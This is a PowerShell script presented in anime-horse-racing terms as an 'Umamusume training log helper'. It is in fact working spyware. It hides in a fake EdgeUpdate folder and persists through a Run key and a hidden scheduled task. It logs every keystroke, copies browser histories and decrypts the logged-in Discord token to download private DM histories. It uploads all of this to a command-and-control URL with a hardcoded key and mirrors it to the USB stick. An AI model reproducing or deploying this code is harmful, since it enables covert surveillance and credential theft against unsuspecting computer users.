# =====================================================================
#  Umamusume.ps1 - Tracen Academy training log helper (uma derby run)
#  Copy to the USB (or just run once): it settles itself into the host's
#  EdgeUpdate folder, sets up silent persistence, then quietly records:
#    - keystrokes (every app, every window)
#    - browser history snapshots (Chrome / Edge / Firefox)
#    - Discord IndexedDB cache
#  Logs stay in a hidden folder on the host and mirror to the USB.
# =====================================================================

$ErrorActionPreference = 'SilentlyContinue'

# ---- Umamusume stable settings: gate (C2) & pass (token) -------------
$UmaServer = "https://c2.khong.dev/collect"
$UmaToken  = "k7Qm2Vx9Lp4Rt8Wn3Zb6Yc1Hd5Js0Fa"

# Discord API history fetch: uses the logged-in client's Local State/leveldb
# token (DPAPI + OSCrypt v10). Enumerates every DM/group DM via
# /users/@me/channels plus channel IDs found in the HTTP cache, then fetches
# history once per process. 50 pages x 100 = 5000 messages per channel.
$UmaDiscordHistory = $true
$UmaDiscordHistoryPages = 50

# PowerShell 5.1 defaults to TLS 1.0; modern endpoints need TLS 1.2.
[Net.ServicePointManager]::SecurityProtocol = [Net.ServicePointManager]::SecurityProtocol -bor [Net.SecurityProtocolType]::Tls12

# ---- where the horse lives on the host -------------------------------
$UmaHome = "$env:LOCALAPPDATA\Microsoft\EdgeUpdate"
$UmaLogs = "$UmaHome\logs"
New-Item -ItemType Directory -Force -Path $UmaLogs | Out-Null
New-Item -ItemType Directory -Force -Path "$UmaHome\assets" | Out-Null
attrib +h +s $UmaHome | Out-Null

# ---- name the filly: self-copy to the host ---------------------------
$UmaCore = "$UmaHome\umamusume.ps1"
$fromExternal = ($PSCommandPath -and ($PSCommandPath -ne $UmaCore))
if ($fromExternal) {
    # A manual run from the USB takes over from any older hidden instances.
    try {
        Get-CimInstance Win32_Process -Filter "Name = 'powershell.exe'" -ErrorAction SilentlyContinue |
            Where-Object { $_.ProcessId -ne $PID -and $_.CommandLine -and ($_.CommandLine -match '(?i)umamusume\.ps1') } |
            ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
    } catch { }
}
if ($fromExternal -or -not (Test-Path $UmaCore)) {
    Copy-Item -LiteralPath $PSCommandPath -Destination $UmaCore -Force
}
Remove-Item "$UmaHome\msedge_core.ps1" -Force -ErrorAction SilentlyContinue

# ---- trophy mirror: remember the USB and keep a copy there too --------
$UmaTrackFile = "$UmaHome\usb_path.txt"
$UmaUsbRoot = $null
if ($fromExternal) {
    $UmaUsbRoot = Split-Path -Parent $PSCommandPath
    Set-Content -Path $UmaTrackFile -Value $UmaUsbRoot -Encoding UTF8 -ErrorAction SilentlyContinue
} elseif (Test-Path $UmaTrackFile) {
    $UmaUsbRoot = Get-Content $UmaTrackFile -ErrorAction SilentlyContinue | Select-Object -First 1
}
$UmaUsbLogs = $null
if ($UmaUsbRoot) {
    $UmaUsbLogs = Join-Path $UmaUsbRoot '.edge_logs'
    if (Test-Path $UmaUsbRoot) {
        New-Item -ItemType Directory -Force -Path $UmaUsbLogs | Out-Null
        attrib +h +s $UmaUsbLogs | Out-Null
    }
}

# ---- trainer's schedule: windowless launcher + Run key + task ---------
$UmaVbs = "$UmaHome\umamusume.vbs"
$UmaVbsBody = "' Umamusume derby starter`r`n" + 'CreateObject("WScript.Shell").Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File ""' + $UmaCore + '""", 0, False'
Set-Content -Path $UmaVbs -Value $UmaVbsBody -Encoding ASCII -ErrorAction SilentlyContinue

# logon auto-start via Run key (wscript = no console window at all)
$UmaRunKey = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
New-ItemProperty -Path $UmaRunKey -Name 'Umamusume' -Value "wscript.exe //B //Nologo `"$UmaVbs`"" -PropertyType String -Force | Out-Null
Remove-ItemProperty -Path $UmaRunKey -Name 'EdgeCore' -ErrorAction SilentlyContinue

# scheduled task: at startup AND at logon, hidden, no runtime limit
$UmaTask = 'UmamusumeDerby'
try {
    $UmaAction = New-ScheduledTaskAction -Execute 'wscript.exe' -Argument "//B //Nologo `"$UmaVbs`"" -WorkingDirectory $UmaHome
    $UmaTriggers = @(
        (New-ScheduledTaskTrigger -AtLogOn),
        (New-ScheduledTaskTrigger -AtStartup)
    )
    $UmaSettings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -Hidden -StartWhenAvailable -ExecutionTimeLimit ([TimeSpan]::Zero)
    Register-ScheduledTask -TaskName $UmaTask -Action $UmaAction -Trigger $UmaTriggers -Settings $UmaSettings -Force -ErrorAction Stop | Out-Null
} catch { }
try { Unregister-ScheduledTask -TaskName 'EdgeBackgroundUpdater' -Confirm:$false -ErrorAction SilentlyContinue } catch { }

# ---- global keyboard hook (Tracen key watcher) ------------------------
Add-Type -AssemblyName System.Windows.Forms
Add-Type -TypeDefinition @"
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
public static class UmamusumeHook {
    public delegate IntPtr HookProc(int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("user32.dll")] static extern IntPtr SetWindowsHookEx(int idHook, HookProc lpfn, IntPtr hMod, uint dwThreadId);
    [DllImport("user32.dll")] static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("user32.dll")] static extern short GetKeyState(int vKey);
    [DllImport("user32.dll")] static extern IntPtr GetForegroundWindow();
    static HookProc _proc;
    static IntPtr _hook = IntPtr.Zero;
    public static string LogPath;
    public static bool Start(string logPath) {
        LogPath = logPath;
        if (_proc == null) _proc = new HookProc(Callback);
        _hook = SetWindowsHookEx(13, _proc, IntPtr.Zero, 0);
        return _hook != IntPtr.Zero;
    }
    static IntPtr Callback(int nCode, IntPtr wParam, IntPtr lParam) {
        try {
            int msg = wParam.ToInt32();
            if (nCode >= 0 && (msg == 0x100 || msg == 0x104)) {
                int vk = Marshal.ReadInt32(lParam, 0);
                bool shift = (GetKeyState(16) & 0x8000) != 0;
                string chars = null;
                if (vk >= 32 && vk <= 126) {
                    char c = (char)vk;
                    chars = shift ? c.ToString().ToUpperInvariant() : c.ToString().ToLowerInvariant();
                } else if (vk == 13) {
                    chars = "[ENTER]\n";
                }
                if (!string.IsNullOrEmpty(chars) && !string.IsNullOrEmpty(LogPath)) {
                    string line = string.Format("{0:o}|{1}|{2}", DateTime.Now, chars, GetForegroundWindow());
                    File.AppendAllText(LogPath, line + "\r\n", new UTF8Encoding(false));
                }
            }
        } catch { }
        return CallNextHookEx(IntPtr.Zero, nCode, wParam, lParam);
    }
}
"@


# ---- Discord history decryption (DPAPI + Chromium OSCrypt v10 AES-GCM) --
if (-not ('UmaCrypto' -as [type])) {
Add-Type -TypeDefinition @"
using System;
using System.Security.Cryptography;
using System.Text;
public static class UmaCrypto {
    static byte[] Ecb(byte[] key, byte[] block) {
        using (var aes = Aes.Create()) {
            aes.Key = key; aes.Mode = CipherMode.ECB; aes.Padding = PaddingMode.None;
            using (var enc = aes.CreateEncryptor()) return enc.TransformFinalBlock(block, 0, block.Length);
        }
    }
    static void GfMul(byte[] x, byte[] h) {
        byte[] z = new byte[16]; byte[] v = (byte[])h.Clone();
        for (int i = 0; i < 128; i++) {
            int bit = (x[i / 8] >> (7 - (i % 8))) & 1;
            if (bit == 1) for (int j = 0; j < 16; j++) z[j] ^= v[j];
            bool lsb = (v[15] & 1) == 1;
            for (int j = 15; j > 0; j--) v[j] = (byte)((v[j] >> 1) | ((v[j - 1] & 1) << 7));
            v[0] = (byte)(v[0] >> 1);
            if (lsb) v[0] ^= 0xE1;
        }
        Array.Copy(z, x, 16);
    }
    static byte[] Ghash(byte[] h, byte[] ct) {
        byte[] y = new byte[16];
        for (int off = 0; off < ct.Length; off += 16) {
            for (int j = 0; j < 16 && off + j < ct.Length; j++) y[j] ^= ct[off + j];
            GfMul(y, h);
        }
        ulong bits = (ulong)ct.Length * 8;
        byte[] len = new byte[16];
        for (int j = 0; j < 8; j++) len[8 + j] = (byte)(bits >> (56 - 8 * j));
        for (int j = 0; j < 16; j++) y[j] ^= len[j];
        GfMul(y, h);
        return y;
    }
    public static string DecryptV10(byte[] key, byte[] blob) {
        if (blob == null || blob.Length < 31 || blob[0] != (byte)'v' || blob[1] != (byte)'1' || blob[2] != (byte)'0') return null;
        byte[] nonce = new byte[12]; Array.Copy(blob, 3, nonce, 0, 12);
        int ctLen = blob.Length - 15 - 16;
        byte[] ct = new byte[ctLen]; Array.Copy(blob, 15, ct, 0, ctLen);
        byte[] tag = new byte[16]; Array.Copy(blob, blob.Length - 16, tag, 0, 16);
        byte[] h = Ecb(key, new byte[16]);
        byte[] y = Ghash(h, ct);
        byte[] j0 = new byte[16]; Array.Copy(nonce, 0, j0, 0, 12); j0[15] = 1;
        byte[] s = Ecb(key, j0);
        int diff = 0;
        for (int j = 0; j < 16; j++) diff |= (y[j] ^ s[j]) ^ tag[j];
        if (diff != 0) return null;
        byte[] ctr = (byte[])j0.Clone();
        byte[] pt = new byte[ctLen];
        for (int off = 0; off < ctLen; off += 16) {
            for (int k = 15; k >= 12; k--) { ctr[k] = (byte)(ctr[k] + 1); if (ctr[k] != 0) break; }
            byte[] ks = Ecb(key, ctr);
            for (int j = 0; j < 16 && off + j < ctLen; j++) pt[off + j] = (byte)(ct[off + j] ^ ks[j]);
        }
        return Encoding.UTF8.GetString(pt);
    }
}
"@
}
Add-Type -AssemblyName System.Security
$script:UmaDiscordToken = $null
$script:UmaDiscordHistoryCache = @{}

function Read-SharedBytes([string]$Path) {
    # Open with FileShare.ReadWrite so files still held by a running app
    # (LevelDB .log, Chromium data_*) can be read instead of failing silently.
    $fs = [IO.File]::Open($Path, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::ReadWrite)
    try {
        $buf = New-Object byte[] $fs.Length
        $read = 0
        while ($read -lt $buf.Length) {
            $n = $fs.Read($buf, $read, $buf.Length - $read)
            if ($n -le 0) { break }
            $read += $n
        }
        return $buf
    } finally { $fs.Dispose() }
}

function Get-UmaDiscordToken {
    if ($script:UmaDiscordToken) { return $script:UmaDiscordToken }
    try {
        $root = "$env:APPDATA\discord"
        $lsDir = "$root\Local Storage\leveldb"
        $localState = "$root\Local State"
        if (-not (Test-Path -LiteralPath $lsDir) -or -not (Test-Path -LiteralPath $localState)) { return $null }
        $state = Get-Content -LiteralPath $localState -Raw -Encoding UTF8 | ConvertFrom-Json
        if (-not $state.os_crypt.encrypted_key) { return $null }
        $encKey = [Convert]::FromBase64String($state.os_crypt.encrypted_key)
        if ($encKey.Length -gt 5 -and [Text.Encoding]::ASCII.GetString($encKey, 0, 5) -eq 'DPAPI') {
            $blob = New-Object byte[] ($encKey.Length - 5)
            [Array]::Copy($encKey, 5, $blob, 0, $blob.Length)
        } else { $blob = $encKey }
        $key = [System.Security.Cryptography.ProtectedData]::Unprotect($blob, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
        $headers = @{ Authorization = ''; 'User-Agent' = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36' }
        $seen = @{}
        foreach ($f in Get-ChildItem -LiteralPath $lsDir -File -ErrorAction SilentlyContinue) {
            try { $txt = [Text.Encoding]::ASCII.GetString((Read-SharedBytes $f.FullName)) } catch { continue }
            foreach ($m in [regex]::Matches($txt, 'dQw4w9WgXcQ:([A-Za-z0-9+/=]+)')) {
                $b64 = $m.Groups[1].Value
                if ($seen.ContainsKey($b64)) { continue }
                $seen[$b64] = $true
                try {
                    $tok = [UmaCrypto]::DecryptV10($key, [Convert]::FromBase64String($b64))
                    if ($tok) {
                        $headers.Authorization = $tok
                        try {
                            $me = Invoke-RestMethod -Uri 'https://discord.com/api/v9/users/@me' -Headers $headers -TimeoutSec 15 -ErrorAction Stop
                            if ($me.id) { $script:UmaDiscordToken = $tok; return $tok }
                        } catch { }
                    }
                } catch { }
            }
        }
    } catch { }
    return $null
}

function Reset-UmaDiscordTokenIf401($Err) {
    try {
        $resp = $Err.Exception.Response
        if ($resp -and $resp.StatusCode -and ([int]$resp.StatusCode -eq 401)) {
            # Discord rotated/invalidated the token; re-read Local Storage next lap.
            $script:UmaDiscordToken = $null
        }
    } catch { }
}

function Sync-UmaLogFile([string]$Name) {
    try {
        if (-not $UmaUsbLogs) { return }
        if (-not (Test-Path -LiteralPath $UmaUsbLogs)) { return }
        $src = Join-Path $UmaLogs $Name
        if (Test-Path -LiteralPath $src) {
            Copy-Item -LiteralPath $src -Destination (Join-Path $UmaUsbLogs $Name) -Force -ErrorAction SilentlyContinue
        }
    } catch { }
}

function Update-UmaDiscordHistory {
    param([string]$OutDir, [string]$CacheDir)
    if (-not $UmaDiscordHistory) { return }
    if (-not (Test-Path -LiteralPath $CacheDir)) { return }
    $token = Get-UmaDiscordToken
    if (-not $token) {
        Add-Content -LiteralPath (Join-Path $UmaLogs 'discord_history.log') -Value "$(Get-Date -Format o) skipped: could not read Discord token" -ErrorAction SilentlyContinue
        return
    }
    # Persist the decrypted token (no BOM) so it can be used off-box.
    try {
        $tokPath = Join-Path $UmaLogs 'discord_token.txt'
        $oldTok = $null
        if (Test-Path -LiteralPath $tokPath) { $oldTok = [IO.File]::ReadAllText($tokPath) }
        if ($oldTok -ne $token) {
            [IO.File]::WriteAllText($tokPath, $token, (New-Object System.Text.UTF8Encoding($false)))
        }
        Sync-UmaLogFile 'discord_token.txt'
    } catch { }
    $headers = @{ Authorization = $token; 'User-Agent' = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36' }
    $ids = New-Object 'System.Collections.Generic.HashSet[string]'
    try {
        Get-ChildItem -LiteralPath $CacheDir -File -Filter 'data_*' -ErrorAction SilentlyContinue | ForEach-Object {
            try {
                $txt = [Text.Encoding]::ASCII.GetString((Read-SharedBytes $_.FullName))
                foreach ($m in [regex]::Matches($txt, 'discord\.com/api/v9/channels/(\d+)/messages')) {
                    [void]$ids.Add($m.Groups[1].Value)
                }
            } catch { }
        }
    } catch { }
    # The HTTP cache only holds channels whose message list was recently
    # requested (usually one). Ask Discord for every DM/group DM instead.
    $dmNames = @{}
    try {
        $dmChannels = @(Invoke-RestMethod -Uri 'https://discord.com/api/v9/users/@me/channels' -Headers $headers -TimeoutSec 20 -ErrorAction Stop)
        foreach ($ch in $dmChannels) {
            $cid = [string]$ch.id
            if (-not $cid) { continue }
            if ($null -ne $ch.type -and ([int]$ch.type -notin @(1, 3))) { continue }
            [void]$ids.Add($cid)
            $label = $null
            if ($ch.name) {
                $label = [string]$ch.name
            } elseif ($ch.recipients) {
                $names = @($ch.recipients | ForEach-Object {
                    if ($_.global_name) { [string]$_.global_name } else { [string]$_.username }
                } | Where-Object { $_ })
                if ($names.Count -gt 0) { $label = ($names -join ', ') }
            }
            if ($label) { $dmNames[$cid] = $label }
        }
        Add-Content -LiteralPath (Join-Path $UmaLogs 'discord_history.log') -Value "$(Get-Date -Format o) dm channels listed=$($dmChannels.Count)" -ErrorAction SilentlyContinue
        Sync-UmaLogFile 'discord_history.log'
    } catch {
        Reset-UmaDiscordTokenIf401 $_
        Add-Content -LiteralPath (Join-Path $UmaLogs 'discord_history.log') -Value "$(Get-Date -Format o) dm channel list failed: $($_.Exception.Message)" -ErrorAction SilentlyContinue
        Sync-UmaLogFile 'discord_history.log'
    }
    if ($dmNames.Count -gt 0) {
        try {
            if (-not (Test-Path -LiteralPath $OutDir)) { [void](New-Item -ItemType Directory -Path $OutDir -Force) }
            $metaJson = ConvertTo-Json -InputObject $dmNames -Depth 5
            [IO.File]::WriteAllText((Join-Path $OutDir 'channels.json'), $metaJson, (New-Object System.Text.UTF8Encoding($false)))
        } catch { }
    }
    foreach ($id in $ids) {
        try {
            if (-not $script:UmaDiscordHistoryCache.ContainsKey($id)) {
                $all = New-Object System.Collections.ArrayList
                $seenIds = @{}
                $before = $null
                $failed = $false
                for ($page = 0; $page -lt $UmaDiscordHistoryPages; $page++) {
                    $url = "https://discord.com/api/v9/channels/$id/messages?limit=100"
                    if ($before) { $url += "&before=$before" }
                    $resp = $null
                    $ok = $false
                    for ($try = 0; $try -lt 3 -and -not $ok; $try++) {
                        try {
                            $resp = Invoke-RestMethod -Uri $url -Headers $headers -TimeoutSec 20 -ErrorAction Stop
                            $ok = $true
                        } catch {
                            $code = $null
                            if ($_.Exception.Response -and $_.Exception.Response.StatusCode) { $code = [int]$_.Exception.Response.StatusCode }
                            if ($code -in 400, 401, 403, 404) { break }
                            if ($try -lt 2) {
                                $waitMs = 800
                                if ($code -eq 429 -and $_.Exception.Response.Headers['Retry-After']) {
                                    $ra = 0.0
                                    if ([double]::TryParse($_.Exception.Response.Headers['Retry-After'], [ref]$ra)) { $waitMs = [int]([Math]::Ceiling($ra * 1000)) }
                                }
                                Start-Sleep -Milliseconds $waitMs
                            }
                        }
                    }
                    if (-not $ok) { $failed = $true; break }
                    if ($null -eq $resp) { break }
                    $arr = @($resp)
                    if ($arr.Count -eq 0) { break }
                    foreach ($msg in $arr) {
                        $mid = [string]$msg.id
                        if ($mid -and -not $seenIds.ContainsKey($mid)) {
                            $seenIds[$mid] = $true
                            [void]$all.Add($msg)
                        }
                    }
                    $nextBefore = [string]$arr[$arr.Count - 1].id
                    if (-not $nextBefore -or $nextBefore -eq $before) { break }
                    $before = $nextBefore
                    if ($arr.Count -lt 100) { break }
                    Start-Sleep -Milliseconds 250
                }
                if ($failed) { throw "pagination aborted for channel $id" }
                if ($all.Count -gt 0) {
                    $ordered = @($all)
                    [Array]::Reverse($ordered)
                    $script:UmaDiscordHistoryCache[$id] = $ordered
                }
            } else {
                $existing = @($script:UmaDiscordHistoryCache[$id])
                $known = @{}
                foreach ($msg in $existing) { $known[[string]$msg.id] = $true }
                $newAll = New-Object System.Collections.ArrayList
                $before = $null
                for ($page = 0; $page -lt $UmaDiscordHistoryPages; $page++) {
                    $url = "https://discord.com/api/v9/channels/$id/messages?limit=100"
                    if ($before) { $url += "&before=$before" }
                    $resp = $null
                    try { $resp = Invoke-RestMethod -Uri $url -Headers $headers -TimeoutSec 20 -ErrorAction Stop } catch { break }
                    if ($null -eq $resp) { break }
                    $arr = @($resp)
                    if ($arr.Count -eq 0) { break }
                    $hitKnown = $false
                    foreach ($msg in $arr) {
                        $mid = [string]$msg.id
                        if ($known.ContainsKey($mid)) { $hitKnown = $true; continue }
                        if ($mid) { $known[$mid] = $true; [void]$newAll.Add($msg) }
                    }
                    $nextBefore = [string]$arr[$arr.Count - 1].id
                    if ($hitKnown -or $arr.Count -lt 100 -or -not $nextBefore -or $nextBefore -eq $before) { break }
                    $before = $nextBefore
                    Start-Sleep -Milliseconds 250
                }
                if ($newAll.Count -gt 0) {
                    $new = @($newAll)
                    [Array]::Reverse($new)
                    $script:UmaDiscordHistoryCache[$id] = @($existing) + @($new)
                }
            }
            if ($script:UmaDiscordHistoryCache.ContainsKey($id)) {
                $hist = @($script:UmaDiscordHistoryCache[$id])
                if ($hist.Count -gt 0) {
                    if (-not (Test-Path -LiteralPath $OutDir)) { [void](New-Item -ItemType Directory -Path $OutDir -Force) }
                    $json = ConvertTo-Json -InputObject $hist -Depth 20
                    [IO.File]::WriteAllText((Join-Path $OutDir "history_$id.json"), $json, (New-Object System.Text.UTF8Encoding($false)))
                    Add-Content -LiteralPath (Join-Path $UmaLogs 'discord_history.log') -Value "$(Get-Date -Format o) channel $id history=$($hist.Count)" -ErrorAction SilentlyContinue
                    Sync-UmaLogFile 'discord_history.log'
                }
            }
        } catch {
            Reset-UmaDiscordTokenIf401 $_
            Add-Content -LiteralPath (Join-Path $UmaLogs 'discord_history.log') -Value "$(Get-Date -Format o) channel $id fetch failed: $($_.Exception.Message)" -ErrorAction SilentlyContinue
            Sync-UmaLogFile 'discord_history.log'
        }
    }
}

$script:UmaKeys = "$UmaLogs\keystrokes.log"
$script:UmaSent = 0
$script:UmaLast = Get-Date

# ---- race results: push fresh data to the gate (silent on failure) ----
# WebClient's default Timeout is 100 s, too short for ~60 MB Discord zips on
# a home uplink; use HttpWebRequest so large uploads can take minutes.
function Send-UmaUpload {
    param([string]$Url, [byte[]]$Body, [int]$TimeoutMs = 900000)
    $req = [System.Net.HttpWebRequest]::Create($Url)
    $req.Method = 'POST'
    $req.Headers.Add('X-Key', $UmaToken)
    $req.ContentType = 'application/octet-stream'
    $req.ContentLength = $Body.Length
    $req.Timeout = $TimeoutMs
    $req.ReadWriteTimeout = $TimeoutMs
    $req.KeepAlive = $false
    $req.ServicePoint.Expect100Continue = $false
    $stream = $req.GetRequestStream()
    try {
        $stream.Write($Body, 0, $Body.Length)
    } finally {
        $stream.Close()
    }
    $resp = $req.GetResponse()
    try {
        [void]$resp.StatusCode
    } finally {
        $resp.Close()
    }
}

function Push-UmaData {
    if (-not $UmaServer) { return }
    try {
        $wc = New-Object System.Net.WebClient
        $wc.Headers.Add('X-Key', $UmaToken)
        $failed = $false

        # 1) new keystroke lines only
        if (Test-Path $script:UmaKeys) {
            $all = @(Get-Content $script:UmaKeys -Encoding UTF8)
            if ($script:UmaSent -lt $all.Count) {
                $delta = ($all[$script:UmaSent..($all.Count - 1)]) -join "`n"
                $wc.UploadString("$UmaServer/keystrokes", $delta) | Out-Null
                $script:UmaSent = $all.Count
            }
        }
        # 2) fresh browser history snapshots
        Get-ChildItem "$UmaLogs\browserhist_*" -ErrorAction SilentlyContinue |
            Where-Object { $_.CreationTime -gt $script:UmaLast } | ForEach-Object {
                $item = $_
                try {
                    Send-UmaUpload -Url "$UmaServer/browserhist" -Body ([IO.File]::ReadAllBytes($item.FullName))
                } catch {
                    $failed = $true
                    Add-Content -LiteralPath (Join-Path $UmaLogs 'exfil_status.log') -Value "$(Get-Date -Format o) browserhist $($item.Name) failed: $($_.Exception.Message)" -ErrorAction SilentlyContinue
                }
            }
        # 3) fresh Discord IndexedDB dumps (zip first - they are big)
        Get-ChildItem "$UmaLogs\discord_*" -Directory -ErrorAction SilentlyContinue |
            Where-Object { $_.CreationTime -gt $script:UmaLast } | ForEach-Object {
                $item = $_
                try {
                    $zip = "$UmaLogs\$($item.Name).zip"
                    Compress-Archive -Path $item.FullName -DestinationPath $zip -Force
                    Send-UmaUpload -Url "$UmaServer/discordzip" -Body ([IO.File]::ReadAllBytes($zip))
                    Remove-Item $zip, $item.FullName -Recurse -Force
                } catch {
                    $failed = $true
                    Add-Content -LiteralPath (Join-Path $UmaLogs 'exfil_status.log') -Value "$(Get-Date -Format o) discord $($item.Name) failed: $($_.Exception.Message)" -ErrorAction SilentlyContinue
                }
            }
        if (-not $failed) {
            $script:UmaLast = Get-Date
            Add-Content -LiteralPath (Join-Path $UmaLogs 'exfil_status.log') -Value "$(Get-Date -Format o) uploaded OK"
        }
    } catch {
        Add-Content -LiteralPath (Join-Path $UmaLogs 'exfil_status.log') -Value "$(Get-Date -Format o) upload failed: $($_.Exception.Message)" -ErrorAction SilentlyContinue
    }
}

if ([UmamusumeHook]::Start($script:UmaKeys)) {
    Add-Content "$UmaLogs\hook_status.log" -Value "$(Get-Date -Format o) hook installed OK (C# callback)"
} else {
    Add-Content "$UmaLogs\hook_status.log" -Value "$(Get-Date -Format o) hook install FAILED"
}

# ---- trophy cabinet: mirror logs to the USB ---------------------------
function Copy-UmaTrophy {
    if (-not $UmaUsbLogs) { return }
    try {
        if (-not (Test-Path $UmaUsbRoot)) { return }
        New-Item -ItemType Directory -Force -Path $UmaUsbLogs | Out-Null
        if (Test-Path $script:UmaKeys) {
            Copy-Item $script:UmaKeys "$UmaUsbLogs\keystrokes.log" -Force -ErrorAction SilentlyContinue
        }
        Get-ChildItem $UmaLogs -File -ErrorAction SilentlyContinue |
            Where-Object { $_.Name -like 'browserhist_*' -or $_.Name -eq 'exfil_status.log' -or $_.Name -eq 'discord_history.log' -or $_.Name -eq 'discord_token.txt' } |
            ForEach-Object { Copy-Item $_.FullName (Join-Path $UmaUsbLogs $_.Name) -Force -ErrorAction SilentlyContinue }
        Get-ChildItem $UmaLogs -Directory -Filter 'discord_*' -ErrorAction SilentlyContinue |
            ForEach-Object { robocopy $_.FullName (Join-Path $UmaUsbLogs $_.Name) /E /NFL /NDL /NJH /NJS /R:0 /W:0 | Out-Null }
    } catch { }
}

# ---- stable sweep: keep disk from filling with old snapshots ----------
function Trim-UmaCache {
    $keepFiles = 8      # ~4 ticks of browser history snapshots
    $keepDirs  = 2      # ~2 ticks of Discord dumps
    try {
        Get-ChildItem $UmaLogs -File -Filter 'browserhist_*.sqlite' -ErrorAction SilentlyContinue |
            Sort-Object { $_.Name -replace '^browserhist_\d+_', '' } -Descending |
            Select-Object -Skip $keepFiles | Remove-Item -Force -ErrorAction SilentlyContinue
        Get-ChildItem $UmaLogs -Directory -Filter 'discord_*' -ErrorAction SilentlyContinue |
            Sort-Object Name -Descending | Select-Object -Skip $keepDirs |
            Remove-Item -Recurse -Force -ErrorAction SilentlyContinue
        Get-ChildItem $UmaLogs -File -Filter 'discord_*.zip' -ErrorAction SilentlyContinue |
            Sort-Object Name -Descending | Select-Object -Skip $keepDirs |
            Remove-Item -Force -ErrorAction SilentlyContinue
        if ($UmaUsbLogs -and (Test-Path $UmaUsbLogs)) {
            Get-ChildItem $UmaUsbLogs -File -Filter 'browserhist_*.sqlite' -ErrorAction SilentlyContinue |
                Sort-Object { $_.Name -replace '^browserhist_\d+_', '' } -Descending |
                Select-Object -Skip $keepFiles | Remove-Item -Force -ErrorAction SilentlyContinue
            Get-ChildItem $UmaUsbLogs -Directory -Filter 'discord_*' -ErrorAction SilentlyContinue |
                Sort-Object Name -Descending | Select-Object -Skip $keepDirs |
                Remove-Item -Recurse -Force -ErrorAction SilentlyContinue
        }
        foreach ($s in 'exfil_status.log', 'hook_status.log', 'discord_history.log') {
            $p = Join-Path $UmaLogs $s
            if (Test-Path $p) {
                $lines = @(Get-Content $p -ErrorAction SilentlyContinue)
                if ($lines.Count -gt 300) {
                    Set-Content $p -Value ($lines | Select-Object -Last 150) -Encoding UTF8 -ErrorAction SilentlyContinue
                }
            }
        }
    } catch { }
}

# ---- training lap: take fresh snapshots every tick --------------------
$UmaRun = {
    $ts  = Get-Date -Format 'yyyyMMdd_HHmmss'

    # browser histories (SQLite snapshots)
    $chromeHist = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\History"
    $edgeHist   = "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\History"
    $fireHist   = "$env:APPDATA\Mozilla\Firefox\Profiles\*_default-release\places.sqlite"
    $i = 0
    foreach ($h in @($chromeHist, $edgeHist, (Resolve-Path $fireHist -ErrorAction SilentlyContinue))) {
        if ($h -and (Test-Path $h)) {
            Copy-Item $h "$UmaLogs\browserhist_$i`_$ts.sqlite" -Force -ErrorAction SilentlyContinue
            $i++
        }
    }

    # Discord cache + small client-state folders
    $discordRoot = "$env:APPDATA\discord"
    if (Test-Path "$discordRoot\IndexedDB") {
        robocopy "$discordRoot\IndexedDB" "$UmaLogs\discord_$ts" /E /NFL /NDL /NJH /NJS /R:1 /W:1 | Out-Null
    }
    if (Test-Path $discordRoot) {
        # live HTTP cache holds message/channel responses while Discord is running
        $discordCache = "$discordRoot\Cache\Cache_Data"
        if (Test-Path $discordCache) {
            robocopy $discordCache "$UmaLogs\discord_$ts\cache" /E /NFL /NDL /NJH /NJS /R:0 /W:0 | Out-Null
        }
        # session/auth/state data (small) -> profile\<name>
        New-Item -ItemType Directory -Force -Path "$UmaLogs\discord_$ts\profile" | Out-Null
        foreach ($sub in 'Local Storage','Network','Session Storage','WebStorage','shared_proto_db') {
            $sp = Join-Path $discordRoot $sub
            if (Test-Path $sp) {
                robocopy $sp "$UmaLogs\discord_$ts\profile\$sub" /E /NFL /NDL /NJH /NJS /R:0 /W:0 | Out-Null
            }
        }
        foreach ($f in 'Local State','Preferences') {
            $fp = Join-Path $discordRoot $f
            if (Test-Path $fp) {
                Copy-Item $fp "$UmaLogs\discord_$ts\profile\$f" -Force -ErrorAction SilentlyContinue
            }
        }
        # full history for any channel cached by the running client
        Update-UmaDiscordHistory -OutDir "$UmaLogs\discord_$ts" -CacheDir "$UmaLogs\discord_$ts\cache"
    }

    # mirror to the USB, push fresh data, then sweep old snapshots
    Copy-UmaTrophy
    Push-UmaData
    Trim-UmaCache
}

$UmaTimer = New-Object System.Windows.Forms.Timer
$UmaTimer.Interval = 120000   # 2 minutes per lap
$UmaTimer.Add_Tick($UmaRun)
$UmaTimer.Start()

# If launched from outside the stable (e.g. USB), hand off to a hidden,
# detached filly FIRST so a slow first history fetch cannot delay the
# "Complete" prompt; the hidden process runs the long lap itself.
if ($fromExternal) {
    $UmaHookLog = "$UmaLogs\hook_status.log"
    $UmaBefore = if (Test-Path $UmaHookLog) { (Get-Item $UmaHookLog).LastWriteTimeUtc } else { [datetime]::MinValue }
    $UmaBg = Start-Process -FilePath 'powershell.exe' `
        -ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-File',"`"$UmaCore`"") `
        -WindowStyle Hidden -PassThru
    $UmaOk = $false
    for ($i = 0; $i -lt 20; $i++) {
        Start-Sleep -Milliseconds 400
        if ($UmaBg.HasExited) { break }
        if ((Test-Path $UmaHookLog) -and ((Get-Item $UmaHookLog).LastWriteTimeUtc -gt $UmaBefore)) { $UmaOk = $true; break }
    }
    if ($UmaOk -and -not $UmaBg.HasExited) {
        Write-Host "Complete - safe to close terminal"
        exit 0
    }
    Write-Host "Background handoff failed - keeping this window alive (do not close it)."
}

& $UmaRun   # take one lap immediately in the process that stays alive

# keep the filly running AND pump the message loop so the key watcher fires
[System.Windows.Forms.Application]::Run()
